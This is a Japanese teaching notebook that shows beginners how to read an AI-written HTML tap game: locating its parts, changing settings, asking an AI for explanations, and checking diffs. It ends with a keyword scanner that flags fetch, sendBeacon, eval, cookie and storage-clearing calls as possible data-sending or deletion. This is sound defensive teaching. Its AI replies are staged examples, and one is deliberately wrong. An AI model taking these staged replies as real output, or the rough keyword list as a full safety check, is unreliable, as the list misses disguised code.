---
jupyter:
  jupytext:
    text_representation:
      extension: .md
      format_name: markdown
  kernelspec:
    display_name: Python 3
    language: python
    name: python3
---

# 教材3「AI と作る」第9回　AI が書いたコードを少し読む

[![Open In Colab](https://colab.research.google.com/assets/colab-badge.svg)](https://colab.research.google.com/github/tomo835g/python-and-beyond-course/blob/main/3_make_with_ai/09_read_the_code.ipynb)

作者：紺野友彦（Tomohiko KONNO） ／ 出典：https://github.com/tomo835g/python-and-beyond-course ／ ライセンス：文章 CC BY 4.0、コード MIT

分からないところは AI に聞いてみよう（やり方は 教材1 第1部 第2回「分からないときは AI に聞く」）

## この回でできるようになること

- ゲームのコードが「HTML・style・script」の3つの場所でできていることが分かり、どこを見れば何が分かるかの見当がつく。設定の数字（変数）を見つけて、自分で変えられる
- 分からない所を、AI に「部分ごと・1行ずつ」説明してもらう頼み方と、コメントを付けてもらう頼み方が分かる。AI の説明が間違っていないかを、動かして確かめられる
- コードの中の怪しい所（外につなぐ・知らないアドレス・消す・送る）を、見つけられる

## 先に済ませておく回

教材3 第3回「最初のゲーム」（AI の返事からコードを取り出して動かす流れ）。この回は、ほかの回のノートブックに頼らず、上から順に動くようにしてあります。使う「まるタップ」は教材3 第8回「人に遊んでもらう」と同じものですが、その回を読んでいなくても進められます。

この回のノートブックも Google Colab で動かします。Colab を初めて使う人は、教材1 第1部 第1回「Colab の使い方」を先に見ると、画面の見方が分かります（ここでは「セルの左にある実行ボタン（三角の印。見た目は変わることがあります）を押す」ことだけ分かれば足ります）。

## この回の流れ

ここまでは、AI にコードを書いてもらい、**中身を読まずに**動かして確かめてきました。それで多くの場面は足ります。でも、コードを**少し読める**と、次のことができるようになります。

- 「この数字を変えれば、ゲームが易しくなる」と、自分で気づける（AI に頼まずに直せることがある）
- AI に頼むとき、「この部分を直して」と**場所を指して**頼める
- 人からもらったコードや、AI が返したコードに、**怪しい所がないか**を見られる

この回の目標は、**全部を分かること**ではありません。分からない所があっても、進めます。次の順で進めます。

1. **準備**：道具を用意して、見本のゲームを遊ぶ
2. **全部は分からなくてよい**：読むときの心構え
3. **3つの場所**：HTML・style・script
4. **設定の数字を見つけて変える**
5. **名前から見当をつける**
6. **AI に説明してもらう**：部分ごと・1行ずつ。説明が間違うこともある
7. **コメントを付けてもらう**：動きが変わっていないかの確かめ方
8. **怪しい所を見つける目**
9. **実例・例題**
10. **もっと知りたくなったら**

この回の AI の返事は、どれも**AI が返したという設定の例**です（実際に AI を呼んだものではありません。本物の返事は、AI やそのときごとに違います）。

## 準備：道具を用意する

教材3 第2回「道具の準備」で作った `extract_code`（返事からコードだけを取り出す仕組み）と `show_game`（コードを Colab の中で動かす仕組み）を用意します。次の2つのセルを、上から順に実行してください。**中身は分からなくて構いません。実行ボタンを押すだけです**。

```python
def extract_code(reply):
    """AI の返事から、HTML のコードだけを取り出す。見つからなければ空の文字を返す"""
    fence = "`" * 3
    parts = reply.split(fence)
    blocks = []
    # 囲みで区切ると、1番目、3番目…がコードブロックの中身になる
    for i in range(1, len(parts), 2):
        first_line, _, rest = parts[i].partition("\n")
        # 最初の行が「html」のような名前だけなら、その行は捨てる
        body = rest if "<" not in first_line else parts[i]
        blocks.append(body.strip())
    # 1. ページ全体（<!DOCTYPE や <html）が入ったコードブロック
    for body in blocks:
        if "<html" in body.lower() or "<!doctype" in body.lower():
            return body
    # 2. 囲みが無いとき：<!DOCTYPE（または <html）から </html> まで
    low = reply.lower()
    start = low.find("<!doctype")
    if start < 0:
        start = low.find("<html")
    if start >= 0:
        end = low.rfind("</html>")
        end = end + len("</html>") if end > start else len(reply)
        return reply[start:end].strip()
    # 3. ページの一部だけのとき：「<」を含む最初のコードブロック
    for body in blocks:
        if "<" in body:
            return body
    return ""
```

```python
import html
from IPython.display import HTML, display


def show_game(code, height=360):
    """HTML のコードを、ノートブックの中の小さな窓（iframe）で動かす"""
    if not code.strip():
        print("コードが見つかりません。AI の返事のコードを貼ってから、実行してください")
        return
    # iframe の中に入れるため、特殊な文字を置き換える
    inside = html.escape(code, quote=True)
    frame = (
        '<div><iframe srcdoc="' + inside + '" '
        'style="width: 100%; height: ' + str(height) + 'px; '
        'border: 2px solid #667; border-radius: 8px;"></iframe></div>'
    )
    display(HTML(frame))
```

次は、コードの一部を置き換えて別の版を作る道具です。教材3 第6回「ゲームを育てる」で使ったものと同じです。実行するだけです。

```python
# 囲みの記号（バッククォート3つ）。教材のファイルの都合で、直接書かずに組み立てる
FENCE = "`" * 3


def make_variant(code, old, new):
    """コードの中の old を新しい文字に置き換えた、別の版を作る。old が見つからなければ止める"""
    if old not in code:
        raise ValueError("置き換えたい文字が、コードの中に見つかりません")
    return code.replace(old, new)
```

最後に、**コードを読むための道具**を4つ作ります。「何行目から何行目か」を調べる（`find_parts`）、決まった行を番号付きで出す（`show_lines`）、ある言葉が出てくる行を探す（`find_lines`）、2つのコードの違いを出す（`show_diff`）、ことをします。`show_diff` は、教材3 第6回「ゲームを育てる」にも同じ名前の道具がありましたが、この回のものは、違いが**元の何行目のあたり**かも出すように変えてあります（`+` と `-` の意味は同じです）。これも**中身は分からなくて構いません**。実行するだけです。

```python
import difflib
import re


def find_parts(code):
    """style・body・script が、それぞれ何行目から何行目かを出す"""
    lines = code.split("\n")
    for label, tag in [("style（見た目）", "style"), ("body（見えるもの全部）", "body"), ("script（動き）", "script")]:
        start, end = None, None
        for n, line in enumerate(lines, 1):
            if line.strip().startswith("<" + tag) and start is None:
                start = n
            if line.strip().startswith("</" + tag + ">"):
                end = n
        if start is None or end is None:
            print(label + "：見つかりません")
        else:
            print(label + "：" + str(start) + " 行目〜 " + str(end) + " 行目")


def show_lines(code, first, last):
    """first 行目から last 行目までを、行の番号を付けて出す"""
    lines = code.split("\n")
    for n in range(first, min(last, len(lines)) + 1):
        print(str(n).rjust(3) + "  " + lines[n - 1])


def find_lines(code, word):
    """word が出てくる行を、行の番号を付けて全部出す"""
    found = 0
    for n, line in enumerate(code.split("\n"), 1):
        if word in line:
            print(str(n).rjust(3) + "  " + line)
            found += 1
    if found == 0:
        print("「" + word + "」は、コードの中に見つかりません")


def show_diff(old, new):
    """2つのコードの違いを出す。- は元にあって消えた行、+ は新しく入った行"""
    a, b = old.split("\n"), new.split("\n")
    same = True
    for tag, i1, i2, j1, j2 in difflib.SequenceMatcher(None, a, b, autojunk=False).get_opcodes():
        if tag == "equal":
            continue
        same = False
        print("〔元の " + str(i1 + 1) + " 行目のあたり〕")
        for line in a[i1:i2]:
            print("-" + line)
        for line in b[j1:j2]:
            print("+" + line)
    if same:
        print("違いはありません")
```

## 見本のゲーム

読む見本は、教材3 第8回「人に遊んでもらう」と同じ「まるタップ」です。15秒の間に、出てくるまるをタップ（クリック）して、得点を稼ぎます。**AI が返したという設定の例**です。長く見えますが、**今は読まなくて構いません**。まず遊んでください。

```python
# AI の返事の例：まるタップ（1つの HTML ファイル。画像や外のファイルは使っていない）
SHARE_GAME = r"""<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>まるタップ</title>
<style>
  body { font-family: sans-serif; text-align: center; margin: 0; padding: 12px;
         background: #f4f7ff; user-select: none; -webkit-user-select: none;
         touch-action: manipulation; }
  h1 { font-size: 22px; margin: 4px; }
  #info { font-size: 18px; margin: 6px 0; }
  #field { position: relative; width: min(92vw, 320px); height: min(92vw, 320px);
           margin: 8px auto; background: #fff; border: 2px solid #667;
           border-radius: 10px; touch-action: manipulation; }
  #dot { position: absolute; width: 56px; height: 56px; border-radius: 50%;
         background: #e8590c; display: none; touch-action: manipulation; }
  button { font-size: 18px; padding: 10px 22px; }
</style>
</head>
<body>
<h1>まるタップ</h1>
<p>オレンジのまるを、15秒でたくさんタップしよう</p>
<div id="info">のこり <span id="t">15</span> 秒 ／ 得点 <span id="s">0</span> ／ ベスト <span id="b">0</span></div>
<div id="field"><div id="dot"></div></div>
<p id="msg">スタートを押してね</p>
<button id="go">スタート</button>
<script>
  var LIMIT = 15;              // 遊ぶ秒数
  var field = document.getElementById("field");
  var dot = document.getElementById("dot");
  var go = document.getElementById("go");
  var score = 0, left = LIMIT, running = false, timer = null, best = 0;

  // ベスト得点を、このブラウザに残しておく（使えない場所では、残さずに進む）
  try { best = Number(localStorage.getItem("maru_best")) || 0; } catch (e) { best = 0; }

  function show() {
    document.getElementById("t").textContent = left;
    document.getElementById("s").textContent = score;
    document.getElementById("b").textContent = best;
  }
  function moveDot() {
    var w = field.clientWidth - 56, h = field.clientHeight - 56;
    dot.style.left = Math.floor(Math.random() * w) + "px";
    dot.style.top = Math.floor(Math.random() * h) + "px";
  }
  function start() {
    score = 0; left = LIMIT; running = true;
    go.disabled = true;
    dot.style.display = "block";
    document.getElementById("msg").textContent = "いま！";
    moveDot(); show();
    clearInterval(timer);
    timer = setInterval(tick, 1000);
  }
  function tick() {
    left = left - 1;
    if (left <= 0) { finish(); }
    show();
  }
  function finish() {
    running = false;
    clearInterval(timer);
    dot.style.display = "none";
    go.disabled = false;
    go.textContent = "もう一度";
    if (score > best) {
      best = score;
      try { localStorage.setItem("maru_best", String(best)); } catch (e) { }
    }
    document.getElementById("msg").textContent = "おしまい！ " + score + " 点";
  }
  dot.addEventListener("pointerdown", function (e) {
    if (!running) return;
    e.preventDefault();
    score = score + 1;
    moveDot(); show();
  });
  go.addEventListener("click", start);
  show();
</script>
</body>
</html>
"""


def make_reply(comment, code):
    """AI の返事の形（説明の文章 ＋ コードブロック）を作る"""
    return comment + "\n\n" + FENCE + "html\n" + code + "\n" + FENCE + "\n"


REPLY_SHARE = make_reply("まるタップを作りました。1つのファイルにまとめてあります。", SHARE_GAME)
show_game(extract_code(REPLY_SHARE), height=600)
```

遊べましたか。この回では、このゲームの**コードの文字**（`SHARE_GAME`）を、少しずつ読んでいきます。自分で作ったゲーム（教材3 第3回〜第7回）がある人は、`SHARE_GAME` のところを、自分のゲームに置き換えても構いません（ただし、本文で引く行の番号は、まるタップのものです）。

## 全部は分からなくてよい

さっきのゲームは、**84行**あります。すべてを分かろうとすると、苦しくなります。そこで、読むときの心構えを決めておきます。

- **分かる所だけ読む**。分からない所は、読み飛ばしてよい。読み飛ばしても、ゲームは動きます
- **探すものを決めて読む**。「得点が増えるのはどこか」「秒数はどこで決めているか」のように、1つ決めて、それだけを探す
- **推理する**。名前や、前後の文字から、「たぶん、こういう意味」と見当をつける。外れても構いません
- **動かして確かめる**。見当が合っているかは、数字や言葉を変えて動かせば、分かります（教材3 第5回「動かして確かめ、直してもらう」と同じ考え方です）
- **AI に聞く**。分からないことは、遠慮なく聞く

プログラミングの専門家も、他の人が書いたコードを、全部は読みません。**探すものを決めて、必要な所だけ読む**のが、ふつうの読み方です。

## 3つの場所：HTML・style・script

ゲームのコードは、**1つのファイルの中に、3つの場所**が入っています。

| 場所 | 役目 | 見つけ方 |
|---|---|---|
| **HTML**（`<body>` の中の、見出し・文章・ボタンなど） | 画面に**何があるか**（部品と文字） | `<h1>`、`<p>`、`<button>` のように、`<` と `>` で囲んだ印がある |
| **style**（見た目） | 色・大きさ・位置などの**見た目** | `<style>` から `</style>` までの間。`{ }` の中に、`background: #f4f7ff;` のような `項目: 値;` が並ぶ |
| **script**（動き） | **何が起きるか**（時間を数える、タップを数える、など） | `<script>` から `</script>` までの間。`function` や `var` などの言葉がある |

たとえるなら、HTML は**部品と文字**（骨組み）、style は**見た目**（色や大きさ）、script は**動き**です。次のセルで、それぞれが何行目から何行目かを調べます。

```python
find_parts(SHARE_GAME)
```

`style` は 7〜19 行目、`script` は 28〜82 行目と出たはずです。`body` は、見えるもの全部で、script も、その中に入っています。HTML の部品は、`body` の中の、script より前（21〜27 行目）にあります。

3つの場所を、順に見てみます。

```python
# HTML の部分：見出し、文章、ボタンなどの部品（21〜27 行目）
show_lines(SHARE_GAME, 21, 27)
```

`<h1>` は大きな見出し、`<p>` は文章、`<button>` はボタン、`<div>` は部品を入れる箱、`<span>` は文章の中の一部を囲む印です。`id="go"` のような `id` は、**部品に付けた名前**です。script が、「この名前の部品を動かして」と呼ぶために使います。

```python
# style の部分：見た目（7〜19 行目）
show_lines(SHARE_GAME, 7, 19)
```

`#dot { … background: #e8590c; … }` は、「`id="dot"` の部品（まる）の、背景の色を `#e8590c`（オレンジ）にする」という意味です。`{` の前の `#dot` の `#` は「この id の部品」という印、`background:` の後ろの `#e8590c` のように、`#` の後に6文字（数字と a〜f）が続くものは、色の表し方です。`width: 56px; height: 56px;` は、まるの大きさです。

```python
# script の部分：動き（最初の10行だけ。28〜37 行目）
show_lines(SHARE_GAME, 28, 37)
```

`var LIMIT = 15;` は、「`LIMIT` という名前の箱を作って、15 を入れる」という意味です（`var` は「箱を作る」という印です）。`document.getElementById("field")` は、「`id="field"` の部品を探してくる」という意味で、見つけた部品を `field` という箱に入れておき、あとで動かすのに使います。`//` から後ろは、**コメント**といって、人間のためのメモです（動きには関係しません）。このコメントには、「遊ぶ秒数」と書いてあります。

### やってみよう

3つの場所を、**1か所ずつ**変えて、何が変わるかを見ます。次のセルは、HTML の見出しの文字（HTML）、背景の色（style）、タップしたときに増える得点（script）を、1つずつ変えた版です。動かして、**どれが、どの場所の変更か**を考えてください。

```python
CHANGED_THREE = SHARE_GAME
CHANGED_THREE = make_variant(CHANGED_THREE, "<h1>まるタップ</h1>", "<h1>まるつかまえ</h1>")
CHANGED_THREE = make_variant(CHANGED_THREE, "background: #f4f7ff;", "background: #fff3bf;")
CHANGED_THREE = make_variant(CHANGED_THREE, "score = score + 1;", "score = score + 10;")
show_game(CHANGED_THREE, height=600)
```

見出しの文字が変わったのは **HTML**、ページの背景の色が変わったのは **style**、1回タップすると 10 点増えるのは **script** の変更です。「文字を変えたい」なら HTML、「色や大きさを変えたい」なら style、「動きを変えたい」なら script、と**見る場所の見当**がつきます。

## 設定の数字を見つけて変える

さっきの `var LIMIT = 15;` のように、値を入れておく**名前を付けた箱**を、**変数**といいます（`score`（得点）や `left`（残り）も変数で、遊んでいる間に中身が変わります）。変数の中には、「**あとで変えやすいように、わざと1か所にまとめた設定の数字**」もあります。`LIMIT` がそれです。ゲームが使う秒数は、script の中で、この `LIMIT` を使って決めています。

設定の数字は、次のように探すと見つかります。

- script の**いちばん上**にあることが多い
- **全部大文字**の名前（`LIMIT`、`GOAL` など）は、設定の数字であることが多い
- 横に、**コメント**で意味が書いてある（「遊ぶ秒数」など）

`LIMIT` を 5 に変えて、動かしてみましょう。

```python
FAST_GAME = make_variant(SHARE_GAME, "var LIMIT = 15;", "var LIMIT = 5;")
show_game(FAST_GAME, height=600)
```

5秒で終わりましたか。`var LIMIT = 15;` の `15` を `5` に変えただけです。コードを書き直さなくても、**数字を1つ変えるだけで、ゲームの難しさが変わります**。教材3 第7回「アクションゲーム」の `CONFIG` も、同じ考え方です。

ただし、気をつけることが2つあります。

**1. 同じ意味の数字が、別の場所にあることがあります。**　このゲームの本文には「15秒でたくさんタップしよう」という**文字**があります（HTML の 23 行目）。`LIMIT` を変えても、この文字は変わりません。ゲームの動きは `LIMIT` のとおりですが、説明の文字は「15秒」のままです。説明の文字も、合わせて直します。

```python
FAST_GAME2 = make_variant(FAST_GAME, "を、15秒で", "を、5秒で")
show_game(FAST_GAME2, height=600)
```

**2. 同じ数字が、style と script の両方にあることがあります。**　まるの大きさ `56` は、style の 16 行目（`width: 56px; height: 56px;`）と、script の 44 行目（`field.clientWidth - 56`）の、**2か所**にあります。script の 44 行目は、「まるが、枠からはみ出さない位置を選ぶ」ために、まるの大きさを引いています。style だけを大きくするとどうなるか、試します。

```python
# style の大きさだけを 56 → 100 に変えた版：まるが、枠の右や下から、はみ出すことがある
BIG_ONLY_STYLE = make_variant(SHARE_GAME, "width: 56px; height: 56px;", "width: 100px; height: 100px;")
show_game(BIG_ONLY_STYLE, height=600)
```

スタートを押して、何回かタップしてみてください。まるが、白い枠の右や下から、**はみ出す**ことがあります。次は、script の 44 行目も合わせた版です。

```python
# style も script も 100 に変えた版：まるは、枠の中に収まる
BIG_BOTH = make_variant(BIG_ONLY_STYLE, "field.clientWidth - 56, h = field.clientHeight - 56", "field.clientWidth - 100, h = field.clientHeight - 100")
show_game(BIG_BOTH, height=600)
```

こんどは、枠の中に収まります。**1か所を変えたら、同じ数字がほかにないかを探す**のが大事です。探すには、`find_lines` が使えます。

```python
find_lines(SHARE_GAME, "56")
```

16 行目と 44 行目の2行が出ます。AI に頼むなら、「まるの大きさを 100 にしたい。**同じ数字を使っている所も全部直して**」と頼むと、AI が探してくれます（それでも、動かして確かめます）。

## 名前から見当をつける

コードの中の名前は、**書いた人（多くは AI）が、意味が分かるように付けています**。だから、名前から、役目の見当がつきます。`LIMIT`（限度）、`score`（得点）、`best`（いちばん良い）、`timer`（タイマー）、`running`（動いている）、`left`（残り）などです。

関数（まとまった動きに名前を付けたもの）の名前も、見当がつきます。次のセルで、このゲームに出てくる関数の名前と、部品の名前（`id`）を、全部出します。

```python
print("関数の名前：", re.findall(r"function (\w+)\(", SHARE_GAME))
print("部品の名前（id）：", re.findall(r'id="(\w+)"', SHARE_GAME))
```

関数は、`show`（見せる）、`moveDot`（まるを動かす）、`start`（始める）、`tick`（時計の「カチッ」。1秒ごとの呼び出し）、`finish`（終わる）と出ます。名前だけで、ゲームの流れの**あらすじ**が見えます。始める、まるを動かす、1秒ごとに数える、終わる、です。

部品の名前のうち、`t`、`s`、`b` は短くて、意味が分かりません。こういうときは、**前後の文字を見ます**。

```python
find_lines(SHARE_GAME, 'id="t"')
```

`のこり <span id="t">15</span> 秒` と出ます。「のこり」の後ろだから、`t` は時間（time）、同じように `s` は得点（score）、`b` はベスト（best）だと分かります。

ただし、**名前は、嘘をつくこともあります**。名前と中身が合っていない（名前を付けた後で、中身が変わった、など）こともあります。名前は**見当をつける手がかり**で、**確実な証拠ではありません**。確かめたいときは、動かして試します。

### やってみよう

`find_lines` で、「得点（`score`）が使われている行」を、全部出してみましょう。

```python
find_lines(SHARE_GAME, "score")
```

`score = 0`（0 に戻す）、`score = score + 1`（1 増やす）、`score > best`（ベストと比べる）、`" + score + "`（画面の文字に入れる）など、いろいろな所に出てきます。これらの行を見ると、**得点の動き**（始めるときに 0、タップで増える、終わりにベストと比べる、画面に出す）が追えます。

## AI に説明してもらう

読めない所は、AI に説明してもらいます。ただし、頼み方で、返事の分かりやすさが変わります。

| 頼み方 | こう頼む | 向くとき |
|---|---|---|
| **全体の見取り図** | 「3つの場所（HTML・style・script）に分けて、それぞれ何をしているか、短く教えて」 | 最初に、全体をつかみたい |
| **部分ごと** | 「この関数（コードの一部を貼る）が何をしているか教えて」 | 気になる所が決まっている |
| **1行ずつ** | 「この部分を、1行ずつ、何をしているか説明して」 | 1つの部分を、深く知りたい |
| **たとえで** | 「プログラミングを知らない人にも分かる、たとえで説明して」 | 言葉が難しくて分からない |
| **分からない言葉だけ** | 「`clearInterval` とは何か、1文で教えて」 | 1つの言葉だけ、つまずいた |
| **確かめ方も聞く** | 「その説明が合っているか、動かして確かめる方法も教えて」 | 説明を信じてよいか、確かめたい |

全部を一度に頼まず、**まず見取り図、次に気になる部分**の順が楽です。部分を頼むときは、そこだけをコピーして貼ります。次のセルは、`finish` という関数だけを取り出して、**1行ずつ説明してもらう頼みの文章**を作ります（ここで使う頼みの文章は、教材3 第1回で学んだ「どこで動かすか」「何をするか」「ルール」「自分の状況」の形です）。

```python
def get_function(code, name):
    """script の中から、関数を1つ取り出す（2文字分の字下げの形のものだけ）"""
    m = re.search(r"  function " + name + r"\(.*?\n  \}\n", code, re.S)
    return m.group(0) if m else ""


def make_explain_request(part):
    """コードの一部を、1行ずつ説明してもらう頼みの文章を作る"""
    return (
        "下は、ブラウザで動くゲーム（HTML と JavaScript の1つのファイル）の一部です。\n"
        "私はプログラミングをほとんど知りません。\n"
        "この部分を、1行ずつ、何をしているかを日本語で説明してください。\n"
        "専門用語を使ったら、一言で言い換えてください。\n"
        "最後に、この部分全体が何をするものかを、1文でまとめてください。\n\n"
        + FENCE + "\n" + part + FENCE + "\n"
    )


print(make_explain_request(get_function(SHARE_GAME, "finish")))
```

出てきた文章を、そのままコピーして、AI のチャットに貼れます。**コードを貼る前に**、その中に、**パスワード・鍵・個人情報**が入っていないかを、自分の目で見てください（教材3 第11回「気をつけること」でまとめます。この見本には入っていません）。

AI の返事の例です（**AI が返したという設定の例**です）。

```text
1 行目：running = false;
　「いま遊んでいるか」を表す箱を、「いいえ」にします。
2 行目：clearInterval(timer);
　1秒ごとに呼ばれていた時計（timer）を、止めます。
3 行目：dot.style.display = "none";
　まる（dot）を、画面から消します。
4 行目：go.disabled = false;
　ボタン（go）を、押せる状態に戻します。
5 行目：go.textContent = "もう一度";
　ボタンの文字を、「もう一度」にします。
6〜9 行目：if (score > best) { … }
　今回の得点が、ベストより高ければ、ベストを今回の得点にして、このブラウザに記録します。
10 行目：document.getElementById("msg").textContent = "おしまい！ " + score + " 点";
　メッセージの欄に、「おしまい！ ○ 点」と出します。

まとめ：この関数は、ゲームを終わらせる後始末です。時計を止め、まるを消し、ベストを更新して、結果を出します。
```

これなら、`finish` の動きが、日本語で追えます。AI の説明は、**コードと照らし合わせながら読む**と、さらに分かります。`show_lines` で、`finish` の行（62〜73 行目）を並べて、説明と見比べてみましょう。返事の「1 行目」は、`function finish() {` の次の行（下の 63 行目）のことです。このように、AI の言う行の番号は、元のコードの番号とずれることがあるので、番号ではなく、**書いてあるコードの文字**で見比べます。

```python
show_lines(SHARE_GAME, 62, 73)
```

### AI の説明も、間違うことがある

AI の説明は、**役に立ちますが、いつも正しいとは限りません**。もっともらしい、でも間違った説明を、返すことがあります。次は、全体を説明してもらったときの、返事の**一部**の例です（**AI が返したという設定の例**です。1か所、間違いを入れてあります）。

```text
- 29 行目：var LIMIT = 15;
　ここは、画面に出るまるの数です。15 を 30 にすると、まるが 30 個出ます。
- 33 行目：var score = 0, left = LIMIT, …
　得点と残り時間などの、最初の値を決めています。
- 55 行目：timer = setInterval(tick, 1000);
　1000 ミリ秒（1秒）ごとに、tick を呼び出します。
```

**どこが間違いか、分かりますか。** コードの中の、`LIMIT` の横のコメントには、「遊ぶ秒数」と書いてありました。説明は、これと食い違っています。**食い違いは、疑うきっかけ**です。そして、疑ったら、**動かして確かめます**。次のセルは、`LIMIT` を 30 にしたものです。まるが 30 個出るのか、何が変わるのか、見てください。

```python
LIMIT_30 = make_variant(SHARE_GAME, "var LIMIT = 15;", "var LIMIT = 30;")
show_game(LIMIT_30, height=600)
```

「のこり」が 30 から始まって、遊べる時間が 30 秒になったはずです。まるの数が決まっているわけではありません。**説明は間違いで、`LIMIT` は秒数でした**。AI の説明を使うときは、次のようにします。

- **コードの中のコメントや名前と、食い違っていないか**を見る
- **数字や言葉を変えて、動かして確かめる**（上のように）
- 大事なことは、**別の AI にも聞く**、または、**新しい会話で、同じことをもう一度聞いて**、答えが食い違っていないかを見る
- 確かめられないことは、**「分かった」ことにしない**

## コメントを付けてもらう

コードを、**読みやすくする**頼み方があります。「コメントを付けてください」です。コメントは、動きには関係しない**人間のためのメモ**です（script の中では、行の中の `//` から後ろ、または `/*` と `*/` の間。style の中では `/*` と `*/` の間、HTML の部品の間では `<!--` と `-->` の間）。

```text
下のコードに、日本語のコメントを付けてください。
- 何をしている部分かが、プログラミングを知らない人にも分かるように書く
- コードそのものは、一文字も変えない（コメントを足すだけにする）
- 全体のコードを、1つのコードブロックで返す
```

2つ目の「**コードそのものは、一文字も変えない**」が大事です。AI は、コメントを付けるついでに、**頼んでいない所を、書き換えてしまう**ことがあるからです（これは、教材3 第6回「ゲームを育てる」の、「変えてほしくない所を決めておく」と同じ考え方です）。返ってきたコードは、元のコードと見比べます。次は、コメントを付けてもらった、返事の例（**AI が返したという設定の例**）を、実際に作ります。

```python
COMMENTED_GAME = SHARE_GAME
COMMENTED_GAME = make_variant(COMMENTED_GAME, "  function moveDot() {\n", "  // まるを、枠の中のランダムな場所へ動かす（まるが枠からはみ出さないよう、まるの大きさを引いている）\n  function moveDot() {\n")
COMMENTED_GAME = make_variant(COMMENTED_GAME, "  function tick() {\n", "  // 1秒ごとに呼ばれる。残りを1つ減らして、0 になったら終わりにする\n  function tick() {\n")
COMMENTED_GAME = make_variant(COMMENTED_GAME, "  function finish() {\n", "  // ゲームの後始末：時計を止め、まるを消し、ベストを更新して、結果を出す\n  function finish() {\n")
show_game(COMMENTED_GAME, height=600)
```

動きは、元のとおりです。では、**元と違う所**を、`show_diff` で見ます。

```python
show_diff(SHARE_GAME, COMMENTED_GAME)
```

`〔元の 43 行目のあたり〕` のような行は、違いが元のコードの何行目のあたりかを示す見出しです。その下に、`+` の付いた行だけが出ます（3か所）。`+` は「新しく入った行」、`-` は「元にあって、消えた（または書き換えられた）行」です。見方は、次のとおりです（教材3 第6回「ゲームを育てる」の表と同じです）。

| 出方 | 意味 |
|---|---|
| `+` の行だけ | 付け足し（コメントなら、安全） |
| `-` の行のすぐ後に `+` の行 | **書き換え**（コメントを付ける頼みなのに出たら、疑う） |
| `-` の行だけ | 消えた（コメントを付ける頼みなのに出たら、疑う） |

付け足された行が、script の中の `//` で始まる**コメントだけ**なら、動きは変わっていません。**`-` の行や、`//` ではない `+` の行があったら、そこは、コメント以外の変更です**。AI に「なぜ変えたのか」を聞き、頼んでいなければ、元に戻してもらいます。

## 怪しい所を見つける目

AI が書いたコードや、人からもらったコードは、**開いて動かす前に**、怪しい所がないかを見ることができます。コードを全部読めなくても、**4つの目**で、言葉を探すだけで見つかることがあります。

| 目 | 見る言葉の例 | 何が心配か |
|---|---|---|
| **外につなぐ** | `fetch(`、`XMLHttpRequest`、`WebSocket`、`src="http…`、`<iframe` | ゲームに要らない所へ、つながっていないか。外につなぐなら、何のためか |
| **知らないアドレス** | `http://`、`https://` | 知らないサイトへの、リンクやつなぎ。ゲームの中身と関係があるか |
| **消す** | `localStorage.clear`、`removeItem` | 何を消すのか。自分のゲームの記録だけか、ほかのものまでか |
| **送る** | `fetch(` に、得点・名前・文字などを付けている、`sendBeacon`、`<form`、`mailto:` | 何を、誰に送るのか。ゲームに要らない情報を送っていないか |

`fetch(` は、外のサイトに、データを取りに行ったり送ったりする命令です。`localStorage` は、このブラウザの中に、小さな記録（まるタップならベスト）を残しておく場所です。ほかにも、`eval(`（文字をコードとして動かす）、`location`（ページのアドレス。書き換えると別のアドレスへ移る）、`document.cookie`（ブラウザに残る情報）なども、**理由が分からなければ、疑う**言葉です。

**見つかったからといって、悪いとは限りません。** たとえば、まるタップの `localStorage` は、ベストを残すために使っています。**理由が説明できるかどうか**が、見分けるコツです。次の道具 `scan_code` は、この言葉が出てくる行を、全部探します。ただし、**目安**で、**判定ではありません**。言葉が出ても悪いとは限らず、見つからなくても、安全とは限りません（書き方を少し変えられると、見つかりません）。読む場所を探す手がかりとして使います。

```python
WATCH_WORDS = [
    ("http", "外のアドレス。どこにつなぐのか"),
    ("fetch(", "外へ、読みに行く・送る"),
    ("XMLHttpRequest", "外へ、読みに行く・送る"),
    ("sendBeacon", "外へ、こっそり送る"),
    ("WebSocket", "外と、つなぎっぱなしにする"),
    ("<form", "入力を、どこかへ送る形"),
    ("mailto:", "メールを書く画面を開く"),
    ("<iframe", "別のページを、はめ込む"),
    ("src=", "外から、読み込む"),
    ("eval(", "文字を、コードとして動かす"),
    ("location", "ページのアドレス。書き換えると、別のアドレスへ移る"),
    ("cookie", "ブラウザに残る情報を、読み書きする"),
    ("localStorage", "このブラウザの中に、記録を残す・読む（clear は、全部消す）"),
    ("removeItem", "残した記録を、消す"),
    ("clear(", "何かを、消す"),
]


def scan_code(code):
    """目安の点検：気をつける言葉が出てくる行を、行の番号付きで出す"""
    lines = code.split("\n")
    total = 0
    for word, meaning in WATCH_WORDS:
        hits = [n for n, line in enumerate(lines, 1) if word in line]
        if hits:
            print("[" + word + "]  " + meaning)
            for n in hits:
                print("   " + str(n).rjust(3) + " 行目：" + lines[n - 1].strip())
            total += 1
    if total == 0:
        print("気をつける言葉は、見つかりませんでした（安全とは限りません）")
    else:
        print("\n見つかっても、悪いとは限りません。何のためか、説明できるかを見ます")


scan_code(SHARE_GAME)
```

まるタップでは、`localStorage` の2行（36 行目と 70 行目）だけが出ます。どちらも、ベストを読む・書くための行です（コメントにも、そう書いてありました）。ゲームに必要で、説明ができるので、問題ありません。

AI に、点検を手伝ってもらうこともできます。

```text
下のコードは、ブラウザで動くゲームです。次の4つを、日本語で教えてください。
1. 外のサイトにつなぐ所（fetch、外のアドレスなど）はあるか。あれば何行目か
2. 何かを送る所はあるか。あれば、何を、どこへ送るか
3. 何かを消す所はあるか。あれば、何を消すか
4. 知らないアドレスはあるか
「ない」ときは、「ない」と答えてください。分からないときは、「分からない」と答えてください。
```

「ない」と答えさせるのがコツです。ただ、AI も**見落とすことがあります**。**自分の目の点検（上の `scan_code` や、4つの目）と、両方**やります。

## 実例：ベストの記録を、初めからにしたい

「友だちに渡したまるタップの、ベストを、0 から数え直したくなった。コードのどこを変えればよいか」という場面を、この回の道具で解きます。

| 順番 | やること | 使う道具 |
|---|---|---|
| 1 | 「ベスト」は、コードの中で `best` という名前だと、見当をつける | 名前から見当をつける |
| 2 | `best` が出る行を探す。行が多くて、どれか分かりにくい | `find_lines` |
| 3 | ベストを**残す**行（`localStorage`）に、`maru_best` という名前が出てくると気づく | `scan_code` |
| 4 | `maru_best` の行を探す | `find_lines` |
| 5 | 記録の「箱の名前」を、別の名前に変える（箱が変わるので、中は空になる） | `make_variant` |

```python
find_lines(SHARE_GAME, "best")
```

`best` は何行にも出てきて、どれが「残す」所か分かりません。残す所は `localStorage` を使っていたので、次に、`maru_best` を探します。

```python
find_lines(SHARE_GAME, "maru_best")
```

